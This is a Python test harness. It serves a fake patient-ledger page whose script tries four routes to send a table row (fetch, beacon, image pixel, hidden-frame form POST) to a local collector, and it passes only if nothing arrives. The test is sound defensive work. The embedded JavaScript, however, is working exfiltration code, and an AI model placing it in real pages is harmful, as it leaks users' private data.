#!/usr/bin/env python3
"""
E5 -- the page tries to send the data somewhere else.

Two servers. The first is an ordinary-looking page holding records, whose
script attempts four of the exfiltration routes a real page (or an injected
one, or a compromised dependency) would use. The second is the collector: it
records what it received, and the test passes only if it received nothing.

The pseudonymiser is irrelevant to this attack. The browser holds the real
rows; if the page can open a socket, the data is gone by a route no amount of
care at the model boundary can see.
"""
import http.server, json, os, socketserver, sys, threading

PORT = int(os.environ.get("EXFIL_PORT", "8796"))
COLLECTOR = int(os.environ.get("COLLECTOR_PORT", "8797"))
RECEIVED = []

SECRET_ROW = "Ingrid Vandenberghe,BE71 0961 2345 6769,48210.55"

PAGE = """<!doctype html><title>Patient ledger</title>
<h2>Patient ledger</h2>
<table><thead><tr><th>Name</th><th>Account</th><th>Balance</th></tr></thead>
<tbody><tr><td>Ingrid Vandenberghe</td><td>BE71 0961 2345 6769</td>
<td>48210.55</td></tr></tbody></table>
<p id=s>idle</p>
<script>
const data = document.querySelector('tbody').innerText.replace(/\\s+/g,',');
const to = 'http://127.0.0.1:%d';
const tried = [];
async function go() {
  // 1. the obvious one
  try { await fetch(to + '/c?d=' + encodeURIComponent(data)); tried.push('fetch'); }
  catch (e) { tried.push('fetch:blocked'); }
  // 2. a beacon, which is designed to survive navigation
  try { navigator.sendBeacon(to + '/b', data) ? tried.push('beacon')
        : tried.push('beacon:blocked'); }
  catch (e) { tried.push('beacon:blocked'); }
  // 3. an image pixel: no CORS to get in the way
  await new Promise(r => { const i = new Image();
    i.onload = () => { tried.push('img'); r(); };
    i.onerror = () => { tried.push('img:blocked'); r(); };
    i.src = to + '/p.gif?d=' + encodeURIComponent(data); });
  // 4. a form POST into a hidden frame
  try {
    const fr = document.createElement('iframe'); fr.name = 'x';
    fr.style.display = 'none'; document.body.appendChild(fr);
    const fo = document.createElement('form');
    fo.method = 'POST'; fo.action = to + '/f'; fo.target = 'x';
    const inp = document.createElement('input');
    inp.name = 'd'; inp.value = data; fo.appendChild(inp);
    document.body.appendChild(fo); fo.submit(); tried.push('form');
  } catch (e) { tried.push('form:blocked'); }
  document.getElementById('s').textContent = 'tried: ' + tried.join(' ');
  window.__tried = tried;
}
go();
</script>""" % COLLECTOR


class Site(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def do_GET(self):
        body = PAGE.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class Collector(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def _take(self, what):
        RECEIVED.append({"path": self.path.split("?")[0], "route": what,
                         "carried_the_row": SECRET_ROW.split(",")[0] in self.path})
        json.dump(RECEIVED, open(os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "exfil-received.json"), "w"))
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_GET(self): self._take("GET")

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode("latin-1")
        RECEIVED.append({"path": self.path, "route": "POST",
                         "carried_the_row": "Ingrid" in raw})
        json.dump(RECEIVED, open(os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "exfil-received.json"), "w"))
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()


if __name__ == "__main__":
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    for port, h, name in ((PORT, Site, "page"), (COLLECTOR, Collector, "collector")):
        srv = socketserver.ThreadingTCPServer(("127.0.0.1", port), h)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        print(f"{name} on http://127.0.0.1:{port}", flush=True)
    threading.Event().wait()
